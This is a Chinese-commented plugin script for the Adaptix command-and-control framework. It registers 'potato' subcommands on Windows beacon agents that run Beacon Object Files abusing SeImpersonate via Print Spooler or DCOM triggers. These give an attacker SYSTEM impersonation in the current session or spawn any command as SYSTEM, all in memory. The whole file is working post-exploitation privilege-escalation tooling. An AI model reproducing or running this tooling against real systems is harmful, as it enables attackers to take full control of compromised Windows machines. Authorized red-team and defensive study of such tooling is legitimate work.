# Adaptix 插件入口：把 potato-kit 的 BOF 注册成客户端命令
# 放置：与 bin/ 同级（ax.script_dir() 指向本文件所在目录）
# 载入：客户端 → 主菜单 AxScript → Script manager → Load new → 选本文件

var metadata = {
    name: "potato-kit",
    description: "SeImpersonate 土豆家族（Win7+），BOF 内存执行"
};

// ---------- 公共：定位 bin/ 目录（script_dir() 一般已带结尾 /，这里再兜一层）----------
function kitDir() {
    let d = ax.script_dir();
    if (d.length && d[d.length - 1] !== "/" && d[d.length - 1] !== "\\")
        d = d + "/";
    return d;
}

// ---------- 公共：跑 potato_tail.<arch>.o ----------
function runTail(id, cmdline, mode, cmd, taskName, hook) {
    let bof = kitDir() + "bin/potato_tail." + ax.arch(id) + ".o";
    let p   = ax.bof_pack("int,wstr", [mode, cmd]);
    if (hook)
        ax.execute_alias(id, cmdline, `execute bof "${bof}" ${p}`, taskName, hook);
    else
        ax.execute_alias(id, cmdline, `execute bof "${bof}" ${p}`, taskName);
}

// mode 0：尾段自检（同用户），确认 BOF 通道与本机管道/令牌路径可用
var _c_selftest = ax.create_command("selftest", "Verify the BOF tail (pipe + token) works", "potato selftest");
_c_selftest.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    runTail(id, cmdline, 0, "", "Task: potato selftest (BOF)");
});

// mode 1 + 无 cmd：spooler 触发后直接把 SYSTEM 令牌塞进当前会话（不落地）
var _c_token = ax.create_command("token", "Impersonate SYSTEM via Spooler (no process)", "potato token");
_c_token.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hook = function (task) {
        if (/BeaconUseToken -> SYSTEM/.test(task.text))
            ax.agent_set_impersonate(task.agent, "SYSTEM", true);
        return task;
    };
    runTail(id, cmdline, 1, "", "Task: potato token (BOF, spooler)", hook);
});

// mode 1 + cmd：spooler 触发后以 SYSTEM 起进程
var _c_run = ax.create_command("run", "Spawn a process as SYSTEM via Spooler",
                               "potato run C:\\Windows\\System32\\cmd.exe /c whoami");
_c_run.addArgString("cmd", true);
_c_run.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    runTail(id, cmdline, 1, parsed_json["cmd"], "Task: potato spawn (BOF, spooler)");
});

// mode 2：变体触发端（DCOM/RpcSs/EFS…）——移植后在这里挂参数
var _c_dcom = ax.create_command("dcom", "DCOM-based potato (needs bin/potato_tail mode 2 ported)",
                                "potato dcom token");
_c_dcom.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    runTail(id, cmdline, 2, "", "Task: potato DCOM (BOF)");
});

var cmd_potato = ax.create_command("potato", "SeImpersonate potato family (memory-only BOF)");
cmd_potato.addSubCommands([_c_selftest, _c_token, _c_run, _c_dcom]);

ax.register_commands_group("potato-kit", [cmd_potato], ["beacon"], ["windows"]);
